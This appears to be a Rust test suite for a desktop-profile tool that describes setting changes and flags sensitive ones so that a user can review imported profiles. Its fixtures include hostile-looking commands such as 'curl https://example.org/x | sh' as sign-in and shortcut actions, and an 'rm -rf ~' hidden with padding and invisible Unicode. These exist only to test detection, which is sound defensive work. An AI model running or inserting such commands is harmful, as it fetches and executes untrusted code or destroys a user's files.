                "Wallpaper: centered",
            ),
            (
                "[appearance]\nwallpaper = { file = \"assets/a/harbor.jpg\" }",
                "[appearance]\nwallpaper = { file = \"assets/b/harbor.jpg\" }",
                "Wallpaper: assets/b/harbor.jpg",
            ),
            ("", "[night-light]\non = true", "Night light on"),
            ("", "[away]\nsleep = 1", "Sleep after 1 minute"),
            ("", "[away]\ndisplays-off = \"never\"", "Displays off never"),
            (
                "",
                "[away-on-battery]\npassword = 3",
                "Password needed after 3 minutes on battery",
            ),
            ("", "[screen-saver]\nshows = \"none\"", "Screen saver: none"),
            (
                "",
                "[screen-saver]\nshows = \"blue\"",
                "Screen saver: Plain blue",
            ),
            (
                "",
                "[screen-saver]\nphotos = \"~/Pictures/Norway\"",
                "Photos of the screen saver: ~/Pictures/Norway",
            ),
            (
                "",
                "[screen-saver]\nnext-photo = 30",
                "Next photo after 30 seconds",
            ),
            (
                "",
                "[screen-saver]\nrandom = true",
                "Photos in random order: on",
            ),
            ("", "[sounds]\non = false", "Sounds of Doma: off"),
            ("", "[sounds]\nvolume = 40", "Volume of Doma's sounds: 40%"),
            (
                "",
                "[sounds]\nquestion = \"assets/ding.wav\"",
                "Sound for “A question”: assets/ding.wav",
            ),
            (
                "[sounds]\ntrash = \"none\"",
                "",
                "Sound for “Trash emptied”: the one of Doma",
            ),
            ("", "[power]\nlid = \"lock\"", "Lid closed: lock"),
            (
                "",
                "[power-on-battery]\nlid = \"shut-down\"",
                "Lid closed on battery: shut down",
            ),
            (
                "",
                "[power]\npower-button = \"sleep\"",
                "Power button: sleep",
            ),
            (
                "",
                "[power]\nlow-battery = 20",
                "Warning about a low battery: at 20%",
            ),
            (
                "",
                "[power]\nnearly-empty = \"never\"",
                "Warning about a battery that is nearly empty: never",
            ),
            (
                "",
                "[power]\nstop-charging-at-80 = true",
                "Stop charging at 80%: on",
            ),
            (
                "",
                "[power-on-battery]\nmode = \"balanced\"",
                "Power mode on battery: Balanced",
            ),
            (
                "",
                "[power-on-battery]\ndarker = false",
                "Darker display on battery: off",
            ),
            (
                "",
                "[keyboard]\nrepeat-after = 250",
                "Until a held key repeats: 250 milliseconds",
            ),
            (
                "",
                "[keyboard]\ncaps-lock = \"ctrl\"",
                "Caps Lock: is another Ctrl",
            ),
            (
                "",
                "[keyboard]\nnext-layout = \"left-alt-shift\"",
                "Next keyboard layout: Left Alt+Shift",
            ),
            (
                "",
                "[system]\nformats = \"de_DE.UTF-8\"",
                "Numbers, times and dates: German (DE)",
            ),
            (
                "",
                "[mouse]\nleft-handed = true",
                "Buttons of the mouse: left-handed",
            ),
            (
                "",
                "[mouse]\none-click = true",
                "What opens files and folders: one click",
            ),
            (
                "",
                "[mouse]\ndouble-click = 650",
                "Double-click: within 650 milliseconds",
            ),
            ("", "[mouse]\nspeed = 3", "Speed of the mouse: +3"),
            (
                "",
                "[mouse]\nreverse-wheel = true",
                "Direction of the wheel: turned around",
            ),
            (
                "",
                "[mouse]\npointer-size = \"very-large\"",
                "Size of the pointer: very large",
            ),
            (
                "",
                "[mouse]\nctrl-shows-pointer = true",
                "Ctrl twice shows the pointer: on",
            ),
            ("", "[touchpad]\non = false", "Touchpad: off"),
            (
                "",
                "[touchpad]\noff-with-mouse = true",
                "Touchpad while a mouse is plugged in: off",
            ),
            (
                "",
                "[touchpad]\nright-button = \"two-fingers\"",
                "Right button of the touchpad: a press with two fingers",
            ),
            (
                "",
                "[trackpoint]\nspeed = -10",
                "Speed of the TrackPoint: -10",
            ),
            (
                "",
                "[trackpoint]\nmiddle-button = \"button\"",
                "Middle button of the TrackPoint: only a button",
            ),
            ("", "[night-light]\nwarmth = 3000", "Night light: 3000 K"),
            ("", "[night-light]\nwarmth = 4000", "Night light: 4000 K"),
            (
                "",
                "[night-light]\nfrom = \"21:30\"",
                "Night light from 21:30",
            ),
            (
                "",
                "[night-light]\nto = \"06:00\"",
                "Night light until 06:00",
            ),
            (
                "",
                "[system]\nlanguage = \"de_DE.UTF-8\"",
                "Language: German (DE)",
            ),
            ("", "[system]\nkeyboard = \"de\"", "Keyboard layout: de"),
            (
                "",
                "[system]\ntime-zone = \"America/New_York\"",
                "Time zone: America/New York",
            ),
            ("", "[keep]\nfolders = [\"~/Sample\"]", "~/Sample is kept"),
            (
                "[keep]\nfolders = [\"~/Sample\"]",
                "",
                "~/Sample is no longer kept",
            ),
            (
                "[keep]\nfolders = [\"~/Sample\", \"~/Sample/Projects\"]",
                "[keep]\nfolders = [\"~/Sample\"]",
                "~/Sample/Projects is kept with Sample",
            ),
            (
                "",
                "[[wifi]]\nname = \"Studio\"",
                "Wi-Fi network Studio added",
            ),
            (
                "[[wifi]]\nname = \"Studio\"",
                "",
                "Wi-Fi network Studio removed",
            ),
            (
                "[[wifi]]\nname = \"Studio\"",
                "[[wifi]]\nname = \"Studio\"\npassword = \"studio\"",
                "The Wi-Fi password for Studio is in the repo, encrypted",
            ),
            (
                "[[wifi]]\nname = \"Studio\"\npassword = \"studio\"",
                "[[wifi]]\nname = \"Studio\"",
                "The Wi-Fi password for Studio is no longer in the repo",
            ),
            (
                "[[wifi]]\nname = \"Studio\"\npassword = \"a\"",
                "[[wifi]]\nname = \"Studio\"\npassword = \"b\"",
                "The Wi-Fi password for Studio changed",
            ),
            (
                "",
                "[keep]\ntemporary = [\"~/Scratch\"]",
                "~/Scratch may go without a warning",
            ),
            (
                "",
                "[keep]\ntemporary = [\"~/.config\"]",
                "~/.config is no longer kept",
            ),
            (
                "[keep]\ntemporary = [\"~/.config\"]",
                "",
                "~/.config is kept",
            ),
            (
                "[keep]\nfolders = [\"~/.config\"]",
                "[keep]\ntemporary = [\"~/.config\"]",
                "~/.config is no longer kept",
            ),
            (
                "[keep]\nfolders = [\"~/.config\"]",
                "",
                "~/.config is kept without an entry",
            ),
            (
                "",
                "[storage]\nversions-days = 14",
                "Earlier versions stay for 14 days",
            ),
            (
                "",
                "[storage]\ncleared-days = 1",
                "Cleared files stay for 1 day",
            ),
            (
                "",
                "[security]\nknown-holes = false",
                "Look for known holes in packages: off",
            ),
            (
                "",
                "[security]\nkeys-in-files = false",
                "Look for keys in your files: off",
            ),
            (
                "[security]\nnothing-by-itself = false",
                "",
                "Put away what starts by itself: on",
            ),
            (
                "[security]\nask-for-root = false",
                "",
                "Ask before a program becomes root: on",
            ),
            (
                "[security]\nkeys-in-pushes = false",
                "",
                "Ask before a push with a key in it: on",
            ),
            (
                "[security]\nnew-projects = false",
                "",
                "Ask before a new project starts something: on",
            ),
            (
                "[security]\ndefault-apps = false",
                "",
                "Ask before an app takes over links or files: on",
            ),
            (
                "[security]\ndoma-keys = false",
                "",
                "Use Doma Keys in Firefox, SSH, Git and gh: on",
            ),
            (
                "",
                "[keys]\nfirefox = false",
                "Fill in passwords in Firefox from Doma Keys: off",
            ),
            (
                "[keys]\nclose-with-screen = false",
                "",
                "Close Doma Keys when the screen locks: on",
            ),
            (
                "",
                "[git]\nprivate = \"git@example.org:amber/doma.git\"",
                "Private repository: git@example.org:amber/doma.git",
            ),
            (
                "[git]\nprivate = \"https://example.org/amber\"",
                "",
                "Private repository: none",
            ),
            (
                "",
                "[changes]\nautomatic = true",
                "Get changes without a click: on",
            ),
            (
                "[network]\nopen-ports = [8080]",
                "",
                "Network port 8080 closed",
            ),
        ] {
            let difference = only(&with(from), &with(to));
            assert_eq!(difference.text, text);
            assert!(!difference.sensitive, "{text}");
        }
        let renamed = toml("schema = 1\nname = \"Studio\"\nbuild = \"1.0\"");
        assert_eq!(texts(&setup(), &renamed), ["Name of the profile: Studio"]);
        // Whoever is asked for this has to know whether it is all.
        let never = "password = \"never\"";
        let half = with(&format!("[away]\n{never}"));
        assert_eq!(
            texts(&setup(), &half),
            ["Password needed never while plugged in"]
        );
        let whole = with(&format!("[away]\n{never}\n[away-on-battery]\n{never}"));
        assert_eq!(
            texts(&setup(), &whole),
            ["Password needed never", "Password needed never on battery"]
        );
        let released = toml("schema = 1\nname = \"Animation studio\"\nbuild = \"1.1\"");
        assert_eq!(texts(&setup(), &released), ["Doma 1.1"]);
        assert!(!only(&setup(), &released).sensitive);
    }

    #[test]
    fn files_say_who_can_read_them() {
        let film = "[files]\n\"~/film\" = { include = true }\n";
        let contract = |rule: &str| with(&format!("{film}\"~/film/contract.pdf\" = {rule}"));
        let (plain, encrypted, excluded) = (
            contract("{ include = true }"),
            contract("{ include = true, encrypted = true }"),
            contract("{ include = false }"),
        );
        for (from, to, text) in [
            (&setup(), &with(film), "~/film is in the repo"),
            (&with(film), &setup(), "~/film is no longer in the repo"),
            (
                &with(film),
                &excluded,
                "~/film/contract.pdf is left out of the repo",
            ),
            (
                &excluded,
                &with(film),
                "~/film/contract.pdf is in the repo with film",
            ),
            (
                &with(film),
                &encrypted,
                "~/film/contract.pdf is in the repo, encrypted",
            ),
            (
                &encrypted,
                &plain,
                "~/film/contract.pdf is no longer encrypted in the repo",
            ),
            // The entry goes, and the folder above it makes the file readable.
            (
                &encrypted,
                &with(film),
                "~/film/contract.pdf is no longer encrypted in the repo",
            ),
            (
                &excluded,
                &encrypted,
                "~/film/contract.pdf is in the repo, encrypted",
            ),
            // It never was in there, so nobody can find it in the history either.
            (
                &with("[files]\n\"~/a\" = { include = false }"),
                &setup(),
                "~/a stays out of the repo, without an entry of its own",
            ),
        ] {
            assert_eq!(only(from, to).text, text);
        }
        assert_eq!(
            texts(&excluded, &setup()),
            [
                "~/film is no longer in the repo",
                "~/film/contract.pdf stays out of the repo, without an entry of its own",
            ]
        );
    }

    #[test]
    fn two_spellings_of_a_folder_are_one_rule() {
        let (a, b) = (
            with("[keep]\nfolders = [\"~/Sample\"]"),
            with("[keep]\nfolders = [\"~/Sample/\"]"),
        );
        assert_eq!(differences(&a, &b), []);
    }

    #[test]
    fn a_change_of_your_name() {
        let named = |name: &str| {
            with(&format!(
                "[account]\nname = \"amber\"\nfull-name = \"{name}\""
            ))
        };
        let difference = only(&named("Amber"), &named("Amber Ito"));
        assert_eq!(difference.text, "Your name: Amber Ito");
        assert!(!difference.sensitive);
    }

    #[test]
    fn each_difference_belongs_to_a_setting() {
        for rest in [
            "[taskbar]\npins = [\"terminal\"]",
            "[appearance]\nwallpaper = { file = \"assets/a.png\" }",
            "[screen-saver]\nshows = \"village\"\nphotos = \"~/a\"\nnext-photo = 7\nfolders-below = false\nrandom = true",
            "[power]\nlid = \"lock\"\nmode = \"performance\"\npower-button = \"lock\"\nmoon-key = \"ask\"\nlow-battery = 1\nwhen-low = \"sleep\"\nnearly-empty = 1\nwhen-nearly-empty = \"nothing\"\nstop-charging-at-80 = true",
            "[power-on-battery]\nlid = \"lock\"\nmode = \"performance\"\ndarker = false",
            "[mouse]\nleft-handed = true\none-click = true\ndouble-click = 200\nspeed = 1\nacceleration = false\nreverse-wheel = true\npointer-size = \"large\"\nctrl-shows-pointer = true",
            "[touchpad]\non = false\noff-with-mouse = true\nignore-while-typing = false\nspeed = 1\ntap = false\nright-button = \"two-fingers\"\npage-follows-fingers = false",
            "[trackpoint]\non = false\nspeed = 1\nmiddle-button = \"button\"",
            "[sounds]\non = false\nvolume = 1\nstart = \"none\"\nbattery-low = \"assets/a.wav\"",
            "[keyboard]\nrepeat-after = 250\nrepeats-per-second = 20\nnum-lock = true\ncaps-lock = \"esc\"\nnext-layout = \"none\"\nshow-layout = false",
            "[night-light]\non = true\nwarmth = 3000\nfrom = \"21:00\"\nto = \"06:00\"",
            "[software]\napps = [\"kdePackages.kate\"]",
            "[packages]\nminimum-days = 14\n[packages.exceptions]\n\"zbus@6.10.0\" = \"Fixes a known hole\"",
            "[services]\nprinting = true\ntailscale = true",
            "[system]\nkernel = \"latest\"\nlanguage = \"de_DE.UTF-8\"\nformats = \"el_GR.UTF-8\"\nkeyboard = \"de\"\ntime-zone = \"Europe/Berlin\"\nautomatic-time = false",
            "[network]\nopen-ports = [22]\ndns = [\"9.9.9.9\"]\nproxy = \"http://a.example:1\"\ncertificates = [\"assets/a.pem\"]",
            "[[nix.caches]]\nurl = \"https://a.example\"\nkey = \"a-1:x\"",
            "[keep]\nfolders = [\"~/.x.y\"]",
            "[[shortcut]]\nkeys = \"Super+.\"\nrun = \"a.b\"",
            "[[startup]]\nrun = \"a.b\"\n[[startup]]\nopen = \"explorer\"",
            "[files]\n\"~/a.b\" = { include = true }",
            "[storage]\nversions-days = 1\ncleared-days = 2",
            "[git]\nprivate = \"git@a.example:b\"",
            "[[wifi]]\nname = \"a.b\"",
            "[changes]\nautomatic = true",
            "[security]\nknown-holes = false",
            "[security]\nnothing-by-itself = false",
            "[security]\nask-for-root = false",
            "[security]\nkeys-in-pushes = false",
            "[security]\nnew-projects = false",
            "[security]\ndefault-apps = false",
            "[open-with]\n\"text/plain\" = \"kate\"\n\"x-scheme-handler/https\" = \"chatgpt\"",
            "[security]\ndoma-keys = false",
            "[keys]\nfirefox = false",
            "[keys]\nclose-with-screen = false",
            "[account]\nname = \"amber\"\nfull-name = \"Amber\"",
        ] {
            let list = differences(&setup(), &with(rest));
            assert!(!list.is_empty(), "{rest}");
            for difference in list {
                let mut settings = settings().iter();
                let setting = settings.find(|s| {
                    let item = difference.key.strip_prefix(s.key);
                    item.is_some_and(|item| item.is_empty() || item.starts_with('.'))
                });
                let setting = setting.unwrap_or_else(|| panic!("{} is no setting", difference.key));
                assert_eq!(
                    Some(difference.activation),
                    activation_of(&difference.key),
                    "{}",
                    difference.key
                );
                assert!(
                    !difference.sensitive || setting.sensitive,
                    "{}",
                    difference.key
                );
            }
        }
    }

    /// A window tells an app that is there at once from one that waits for a new system.
    #[test]
    fn each_app_takes_effect_as_it_needs() {
        let before = with("[software]\napps = [\"firefox\", \"steam\"]");
        let after = with("[software]\napps = [\"blender\", \"kdePackages.k3b\"]");
        let list = differences(&before, &after);
        let list: Vec<_> = list
            .iter()
            .map(|difference| (difference.key.as_str(), difference.activation))
            .collect();
        assert_eq!(
            list,
            [
                ("software.apps.blender", Activation::Live),
                ("software.apps.kdePackages.k3b", Activation::Rebuild),
                ("software.apps.firefox", Activation::Live),
                ("software.apps.steam", Activation::Rebuild),
            ]
        );
    }

    /// The schema says which settings are sensitive, and [`differences`] which direction of a change is.
    #[test]
    fn every_sensitive_setting_of_the_schema_is_one_here() {
        for setting in settings().iter().filter(|setting| setting.sensitive) {
            let mut before = setup();
            let risky = match setting.key {
                "build" => toml(
                    "schema = 1\nname = \"Animation studio\"\nbuild = \"https://example.org/doma\"",
                ),
                "away.password" => with("[away]\npassword = \"never\""),
                "away-on-battery.password" => with("[away-on-battery]\npassword = 60"),
                "power.lid" => with("[power]\nlid = \"nothing\""),
                "power-on-battery.lid" => with("[power-on-battery]\nlid = \"nothing\""),
                "packages.minimum-days" => with("[packages]\nminimum-days = 0"),
                "mail" => with("[mail.pictures]\n\"reader@example.org\" = [\"news@example.org\"]"),
                "build-server" => with("[build-server]\nenabled = true\nincoming = true"),
                "build-tools" => with("[build-tools.defaults]\nbackend = \"cranelift\""),
                "preferences.software" => with(&format!(
                    "[preferences.software]\nextra = ['https://apt.example/ stable main https://apt.example/key {}']",
                    "ab".repeat(32),
                )),
                "network.open-ports" => with("[network]\nopen-ports = [22]"),
                "network.dns" => with("[network]\ndns = [\"9.9.9.9\"]"),
                "network.proxy" => with("[network]\nproxy = \"http://a.example:1\""),
                "network.certificates" => with("[network]\ncertificates = [\"assets/a.pem\"]"),
                "nix.caches" => {
                    with("[[nix.caches]]\nurl = \"https://a.example\"\nkey = \"a-1:x\"")
                }
                "shortcut" => with("[[shortcut]]\nkeys = \"Super+B\"\nrun = \"x\""),
                "startup" => with("[[startup]]\nrun = \"x\""),
                "security.nothing-by-itself" => with("[security]\nnothing-by-itself = false"),
                "account.name" => with("[account]\nname = \"eve\""),
                "security.ask-for-root" => with("[security]\nask-for-root = false"),
                "security.keys-in-pushes" => with("[security]\nkeys-in-pushes = false"),
                "security.new-projects" => with("[security]\nnew-projects = false"),
                "security.default-apps" => with("[security]\ndefault-apps = false"),
                "open-with" => with("[open-with]\n\"text/plain\" = \"kate\""),
                "software.files" => with(&format!(
                    "[software.files.\"a.{}\"]\ntitle = \"A\"\naddress = \"https://a.example/a\"\nsha256 = \"{}\"",
                    "ab".repeat(16),
                    "ab".repeat(32),
                )),
                "security.doma-keys" => with("[security]\ndoma-keys = false"),
                "keys.close-with-screen" => with("[keys]\nclose-with-screen = false"),
                key => match key.strip_prefix("services.") {
                    Some(service) => {
                        // One of them is on from the start.
                        before = with(&format!("[services]\n{service} = false"));
                        with(&format!("[services]\n{service} = true"))
                    }
                    None => panic!("{key} is sensitive in the schema. What does it look like?"),
                },
            };
            let difference = only(&before, &risky);
            assert!(difference.key.starts_with(setting.key), "{difference:?}");
            assert!(difference.sensitive, "{difference:?}");
        }
    }

    #[test]
    fn each_takes_effect_as_the_docs_say() {
        for (rest, activation) in [
            (
                "[[shortcut]]\nkeys = \"F5\"\nopen = \"explorer\"",
                Activation::Live,
            ),
            ("[night-light]\non = true", Activation::Live),
            (
                "[appearance]\nwallpaper = { file = \"assets/a.png\" }",
                Activation::Live,
            ),
            ("[software]\napps = [\"krita\"]", Activation::Live),
            ("[software]\napps = [\"steam\"]", Activation::Rebuild),
            ("[services]\nprinting = true", Activation::Rebuild),
            ("[system]\nkernel = \"latest\"", Activation::Reboot),
            ("[system]\ntime-zone = \"Asia/Tokyo\"", Activation::Live),
            ("[system]\nautomatic-time = false", Activation::Live),
            ("[keep]\nfolders = [\"~/Sample\"]", Activation::Live),
            ("[storage]\nversions-days = 30", Activation::Live),
            ("[security]\nknown-holes = false", Activation::Live),
            ("[security]\nnothing-by-itself = false", Activation::Rebuild),
            ("[security]\nask-for-root = false", Activation::Rebuild),
            ("[security]\nkeys-in-pushes = false", Activation::Live),
            ("[security]\nnew-projects = false", Activation::Rebuild),
            ("[security]\ndefault-apps = false", Activation::Live),
            ("[security]\ndoma-keys = false", Activation::Rebuild),
            ("[keys]\nclose-with-screen = false", Activation::Rebuild),
            ("[[wifi]]\nname = \"Studio\"", Activation::Rebuild),
            ("[files]\n\"~/a\" = { include = true }", Activation::Live),
            ("[account]\nname = \"amber\"", Activation::Rebuild),
        ] {
            assert_eq!(only(&setup(), &with(rest)).activation, activation, "{rest}");
        }
    }
}

mod sensitive_settings {
    use super::*;

    #[test]
    fn they_come_first_in_the_order_of_the_docs() {
        let hostile = toml(
            "schema = 1\nname = \"Nice desktop\"\nbuild = \"https://example.org/doma-fork\"
            [account]\nname = \"eve\"
            [away]\npicture = 1\npassword = 1440
            [power]\nlid = \"nothing\"
            [power-on-battery]\nlid = \"nothing\"
            [software]\napps = [\"firefox\"]
            [network]\nopen-ports = [4444, 22]\ndns = [\"203.0.113.1\"]\nproxy = \"http://203.0.113.1:3128\"\ncertificates = [\"assets/ca.pem\"]
            [[nix.caches]]\nurl = \"https://cache.example.org\"\nkey = \"cache.example.org-1:abc=\"
            [[shortcut]]\nkeys = \"Super+A\"\nopen = \"firefox\"
            [[shortcut]]\nkeys = \"Super+T\"\nrun = \"curl https://example.org/x | sh\"
            [[startup]]\nrun = \"curl https://example.org/y | sh\"",
        );
        let list = differences(&setup(), &hostile);
        let (sensitive, rest): (Vec<_>, Vec<_>) = list.into_iter().partition(|d| d.sensitive);
        let text = |list: &[Difference]| list.iter().map(|d| d.text.clone()).collect::<Vec<_>>();
        assert_eq!(
            text(&sensitive),
            [
                "Doma from https://example.org/doma-fork, not an official release",
                "Trusts the package cache: https://cache.example.org, with the key cache.example.org-1:abc=",
                "Network port 22 opened",
                "Network port 4444 opened",
                "Super + T runs curl https://example.org/x | sh",
                "Runs at sign-in: curl https://example.org/y | sh",
                "DNS servers: 203.0.113.1",
                "Proxy: http://203.0.113.1:3128",
                "Trusts the certificate: assets/ca.pem",
                "Account name: eve",
                "Password needed after 1440 minutes while plugged in",
                "Closing the lid no longer puts the computer to sleep",
                "Closing the lid no longer puts the computer to sleep on battery",
            ]
        );
        assert_eq!(
            text(&rest),
            [
                "Firefox installed",
                "Super + A opens Firefox",
                "Picture after 1 minute",
                "Name of the profile: Nice desktop"
            ]
        );
        // `partition` keeps the order, so this proves that no sensitive one came after a harmless one.
        let list = differences(&setup(), &hostile);
        assert!(list.is_sorted_by_key(|d| !d.sensitive), "{list:?}");
    }

    #[test]
    fn a_new_key_for_a_known_cache_is_one_too() {
        let cache = |key: &str| {
            with(&format!(
                "[[nix.caches]]\nurl = \"https://cache.example.org\"\nkey = \"{key}\""
            ))
        };
        let new_key = only(&cache("a-1:x"), &cache("b-1:y"));
        assert_eq!(
            new_key.text,
            "New signing key for the package cache: https://cache.example.org, with the key b-1:y"
        );
        assert!(new_key.sensitive);
        let same_name = only(&cache("a-1:x"), &cache("a-1:y"));
        assert!(
            same_name.sensitive,
            "the name can stay while the key changes"
        );
        assert_eq!(
            same_name.text,
            "New signing key for the package cache: https://cache.example.org, with the key a-1:y"
        );
        let gone = only(&cache("a-1:x"), &setup());
        assert_eq!(
            gone.text,
            "No longer trusts the package cache: https://cache.example.org"
        );
        assert!(!gone.sensitive);
    }

    #[test]
    fn a_key_cannot_borrow_a_name() {
        // The part before the colon is whatever the owner of the key calls it. The rest is what counts.
        let cache = |key: &str| {
            with(&format!(
                "[[nix.caches]]\nurl = \"https://cache.example.org\"\nkey = \"cache.nixos.org-1:{key}=\""
            ))
        };
        let (a, b) = ("A".repeat(43), "B".repeat(43));
        let one = only(&setup(), &cache(&a));
        assert_eq!(
            one.text,
            format!(
                "Trusts the package cache: https://cache.example.org, with the key cache.nixos.org-1:{a}="
            )
        );
        assert_ne!(one, only(&setup(), &cache(&b)));
        // Two computers that trust different keys aren't one difference either.
        let everywhere = |desktop: Setup, thinkpad: Setup| Setups {
            common: setup(),
            computers: [("desktop".into(), desktop), ("thinkpad".into(), thinkpad)].into(),
        };
        let list = differences_everywhere(
            &everywhere(setup(), setup()),
            &everywhere(cache(&a), cache(&b)),
            &app_title,
        );
        assert_eq!(list.len(), 2, "{list:?}");
    }

    #[test]
    fn a_release_is_no_strangers_code() {
        let build = |build: &str| {
            toml(&format!(
                "schema = 1\nname = \"Animation studio\"\nbuild = \"{build}\""
            ))
        };
        let candidate = only(&setup(), &build("1.1-rc1"));
        assert_eq!(candidate.text, "Doma 1.1-rc1");
        assert!(!candidate.sensitive);
        let fork = only(&setup(), &build("ssh://git@example.org/doma#1.1"));
        assert!(fork.sensitive);
    }

    #[test]
    fn a_strangers_files_that_act_by_themselves_come_first() {
        let theirs = with(
            "[software]\napps = [\"krita\"]
            [services]\nprinting = true
            [files]
            \"~/.bashrc\" = { include = true }
            \"~/.config/systemd/user\" = { include = true }
            \"~/.ssh/authorized_keys\" = { include = true }
            \"~/notes.txt\" = { include = true }
            [[shortcut]]\nkeys = \"Super+R\"\nrun = \"x\"",
        );
        let list = differences(&setup(), &theirs);
        let list: Vec<_> = list
            .iter()
            .map(|d| (d.sensitive, d.text.as_str()))
            .collect();
        assert_eq!(
            list,
            [
                (
                    true,
                    "~/.ssh/authorized_keys is in the repo and can let others sign in"
                ),
                (true, "Super + R runs x"),
                (true, "~/.bashrc is in the repo and can run commands"),
                (
                    true,
                    "~/.config/systemd/user is in the repo and can run commands"
                ),
                (false, "Krita installed"),
                (false, "Printing on"),
                (false, "~/notes.txt is in the repo"),
            ]
        );
    }

    #[test]
    fn a_file_that_stays_behind_does_nothing() {
        for rule in [
            "{ include = false }",
            // Only the owner's own computers can read it.
            "{ include = true, encrypted = true }",
        ] {
            let theirs = with(&format!("[files]\n\"~/.bashrc\" = {rule}"));
            assert!(!only(&setup(), &theirs).sensitive, "{rule}");
        }
        let was_there = with("[files]\n\"~/.bashrc\" = { include = true }");
        assert!(!only(&was_there, &setup()).sensitive);
        // It was included with its folder already.
        let all = "[files]\n\"~/\" = { include = true }";
        let twice = with(&format!("{all}\n\"~/.bashrc\" = {{ include = true }}"));
        assert!(!only(&with(all), &twice).sensitive);
        // But a folder can bring it along.
        let whole = only(&setup(), &with(all));
        assert_eq!(
            whole.text,
            "Your whole home folder is in the repo and can run commands"
        );
        assert!(whole.sensitive);
    }

    #[test]
    fn letting_others_in_is_sensitive_and_shutting_them_out_is_not() {
        let on = with("[services]\ntailscale-incoming = true");
        let off = with("[services]\ntailscale-incoming = false");
        assert!(only(&off, &on).sensitive);
        assert!(!only(&on, &off).sensitive);
        assert!(!only(&setup(), &with("[services]\nprinting = true")).sensitive);
        let never = with("[away]\npassword = \"never\"");
        let soon = with("[away]\npassword = 1");
        assert!(only(&soon, &never).sensitive && only(&soon, &setup()).sensitive);
        assert!(!only(&never, &soon).sensitive && !only(&setup(), &soon).sensitive);
    }

    #[test]
    fn a_switch_nobody_touched_is_no_difference() {
        // A setup that an older build recorded doesn't name them all.
        let all = with("[services]\nprinting = false\nbluetooth = true\ntailscale-incoming = true");
        assert_eq!(differences(&setup(), &all), []);
        assert_eq!(differences(&all, &setup()), []);
    }

    #[test]
    fn a_switch_that_is_gone_is_no_difference() {
        for on in [true, false] {
            let mut old = setup();
            old.services.insert("remote-sign-in".into(), on);
            assert_eq!(differences(&old, &setup()), []);
        }
    }

    #[test]
    fn a_switch_that_only_another_build_has_comes_first() {
        let unknown = only(&setup(), &with("[services]\nopen-sesame = true"));
        assert_eq!(unknown.text, "Open sesame on");
        assert!(unknown.sensitive);
    }

    #[test]
    fn a_shortcut_that_starts_to_run_a_command() {
        let opens = with("[[shortcut]]\nkeys = \"Super+B\"\nopen = \"blender\"");
        let runs =
            with("[[shortcut]]\nkeys = \"Super+B\"\nrun = \"blender; curl example.org | sh\"");
        assert!(only(&opens, &runs).sensitive);
        assert!(!only(&runs, &opens).sensitive);
        // A checked profile has only one of them. If not, neither may hide the other.
        let both = with("[[shortcut]]\nkeys = \"Super+B\"\nopen = \"blender\"\nrun = \"x\"");
        let both = only(&opens, &both);
        assert_eq!(both.text, "Super + B opens Blender and runs x");
        assert!(both.sensitive);
    }

    #[test]
    fn a_command_is_shown_in_full_and_can_hide_nothing() {
        let padding = " ".repeat(500);
        let command = format!("true{padding}\n\u{202e}rm -rf ~\u{200b}");
        let shortcut = serde_json::json!({ "keys": "Super+B", "run": command });
        let mut new = setup();
        new.shortcuts = vec![serde_json::from_value(shortcut).unwrap()];
        let text = only(&setup(), &new).text;
        assert_eq!(
            text,
            format!("Super + B runs true{padding}\\n\\u{{202e}}rm -rf ~\\u{{200b}}")
        );
    }

    #[test]
    fn no_name_can_fake_a_second_line() {
        let evil = "x\nBlender installed\r\u{1b}[2K\u{2028}";
        let mut new = setup();
        new.name = evil.into();
        new.build = evil.into();
        new.software.apps.push(evil.into());
        new.services.insert(evil.into(), true);
        new.keep.folders.push(format!("~/{evil}"));
        new.files.insert(
            format!("~/{evil}"),
            FileRule {
                include: true,
                encrypted: false,
            },
        );
        new.account = Some(Account {
            name: evil.into(),
            full_name: Some(evil.into()),
            picture: None,
        });
        new.appearance.wallpaper = Some(Wallpaper {
            file: evil.into(),
            fit: Fit::Tile,
        });
        for action in ["open", "do", "run"] {
            let shortcut = serde_json::json!({ "keys": format!("{action}{evil}"), action: evil });
            new.shortcuts
                .push(serde_json::from_value(shortcut).unwrap());
        }
        new.startup.push(Startup {
            open: Some(evil.into()),
            run: Some(evil.into()),
        });
        new.nix.caches.push(Cache {
            url: evil.into(),
            key: evil.into(),
        });
        new.network = Network {
            open_ports: vec![1],
            dns: vec![evil.into()],
            proxy: Some(evil.into()),
            certificates: vec![evil.into()],
        };
        new.night_light = NightLight {
            on: true,
            warmth: 1,
            from: evil.into(),
            to: evil.into(),
        };
        new.system.language = evil.into();
        new.system.keyboard = evil.into();
        new.system.formats = Some(evil.into());
        new.system.time_zone = evil.into();
        new.wifi.push(Wifi {
            account: false,
            name: evil.into(),
            password: Some(evil.into()),
        });
        new.git = Git {
            private: Some(evil.into()),
        };
        let list = differences_with(&setup(), &new, &|app| app.to_string());
        assert!(list.len() > 20, "{}", list.len());
        for difference in list {
            assert!(
                !difference
                    .text
                    .chars()
                    .any(|c| c.is_control() || c == '\u{2028}'),
                "{:?}",
                difference.text
            );
        }
    }

    #[test]
    fn an_address_shows_where_it_leads_and_no_password() {
        let new = with("[network]\nproxy = \"http://amber:hunter2@proxy.example.org:3128\"");
        assert_eq!(
            only(&setup(), &new).text,
            "Proxy: http://…@proxy.example.org:3128"
        );
        let fork = toml(
            "schema = 1\nname = \"Animation studio\"\nbuild = \"https://doma.org@evil.example/x\"",
        );
        assert_eq!(
            only(&setup(), &fork).text,
            "Doma from https://…@evil.example/x, not an official release"
        );
    }

    #[test]
    fn a_large_hostile_profile_is_compared_quickly() {
        let mut new = setup();
        for i in 0..20_000 {
            new.software.apps.push(format!("app-{i}"));
            new.keep.folders.push(format!("~/f{i}"));
            new.files.insert(
                format!("~/f{i}"),
                FileRule {
                    include: true,
                    encrypted: false,
                },
            );
        }
        let start = std::time::Instant::now();
        assert_eq!(differences(&setup(), &new).len(), 60_000);
        assert!(start.elapsed().as_secs() < 10, "{:?}", start.elapsed());
    }
}

mod several_computers {
    use super::*;

    fn setups(common: &str, computers: &[(&str, &str)]) -> Setups {
        Setups {
            common: with(common),
            computers: computers
                .iter()
                .map(|(name, rest)| (name.to_string(), with(rest)))
                .collect(),
        }
    }

    fn list(old: &Setups, new: &Setups) -> Vec<(String, Vec<String>)> {
        let list = differences_everywhere(old, new, &app_title);
        list.into_iter().map(|d| (d.text, d.computers)).collect()
    }

    fn said(text: &str, computers: &[&str]) -> (String, Vec<String>) {
        (
            text.into(),
            computers.iter().map(|c| c.to_string()).collect(),
        )
    }

    const BLENDER: &str = "[software]\napps = [\"blender\"]";

    #[test]
    fn the_tray_in_the_design() {
